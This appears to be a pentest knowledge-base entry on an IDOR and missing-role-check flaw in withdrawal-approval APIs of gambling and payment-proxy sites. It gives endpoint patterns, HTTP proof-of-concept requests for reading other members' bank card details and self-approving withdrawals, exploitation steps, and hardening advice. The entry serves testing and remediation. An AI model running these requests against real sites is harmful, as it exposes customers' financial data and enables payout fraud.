---
title: Withdrawal Approval Interface IDOR (Read Others' Bank Cards / Change Approval Status)
cve: None (business logic)
severity: critical
cvss: 9.1
product: Gambling turnkey sites / payment proxy services
versions: Any
ports: 80, 443
keywords: withdrawal, withdraw, approval, approve, bank card, IDOR
entry: Two forms, pick one (Query/JSON), go by packet capture
verified: false
sources: Compiled from public sources (business logic class, no CVE)
---

## Fingerprint

Two common forms, both may appear during packet capture (**a given site only uses one** — don't apply the Query form to JSON-based sites):

```
Query form:  /api/withdraw/list?status=pending&pageNo=1
             /api/withdraw/detail?id=100234
             /api/withdraw/approve?id=100234&state=approved
JSON form:   POST /api/withdraw/approve     {"id":100234,"state":"approved"}
             POST /api/admin/withdraw/audit {"orderNo":"...","result":"pass"}
Others:      /api/member/bank?uid=          /api/finance/order/confirm
```

Approval-type endpoints are often placed on the **front-end same domain** (`www.` or `m.`), hidden only by the front-end menu.

## Prerequisites

- **Two** regular member accounts on the same site (A and B, each using only their own data) — using only "your own old/cancelled orders" as a control will cause false positives: being able to see your own orders does not prove IDOR.
- Each account places one minimal-amount withdrawal, yielding one `id` each.

## PoC

```http
### 0) Baseline: A's token reads A's order (should be 200) — one set per form, pick one based on packet capture
GET  /api/withdraw/detail?id=<A's order> HTTP/1.1
POST /api/withdraw/detail HTTP/1.1
{"id":<A's order>}

### 1) Unauthorized read: A's token reads B's order (the only reliable evidence of IDOR)
GET  /api/withdraw/detail?id=<B's order> HTTP/1.1
POST /api/withdraw/detail HTTP/1.1
{"id":<B's order>}

### 2) Approval action lacks role check: A's token approves A's own order (Query or JSON, pick one)
POST /api/withdraw/approve?id=<A's order>&state=approved HTTP/1.1
POST /api/withdraw/approve HTTP/1.1
Content-Type: application/json
{"id":<A's order>,"state":"approved"}
```

## Exploitation Steps

1. A and B each place one minimal-amount withdrawal; record both `id`s and initial status (pending).
2. Fire step 1: response returns B's name/card number/bank ⇒ unauthorized read confirmed (this is the **primary evidence** for IDOR).
3. Fire step 2: returns 2xx and A's order goes pending → approved ⇒ approval action lacks role check (only fire against A's own order).
4. Re-read `detail`/`list` to confirm the status was persisted, not just a success response; absence of an approval entry in the member UI is only corroborating evidence, not primary evidence.
5. **Caveat**: self-approval passing ≠ money actually goes out. Whether payout actually occurs depends on secondary review, payout risk control, and channel reconciliation — this corpus does not cover that; mark as "unverified" in the report.
6. Evidence: one response of A reading B's data (redacted) + before/after status of A approving their own order; void the test orders and record the order numbers.

## Fix and Mitigation (Hardening)

- Move approval endpoints to a separate admin domain + strict role check (finance role) + two-level approval + idempotency (each order allows only one status transition).
- Filter list/detail by `uid` with row-level authorization; return only the last four digits of bank card numbers.
- Write audit logs for all status changes (operator, IP, time, before/after status).

## References

- OWASP API Security Top 10: API5 BFLA; OWASP WSTG-BUSL-01.
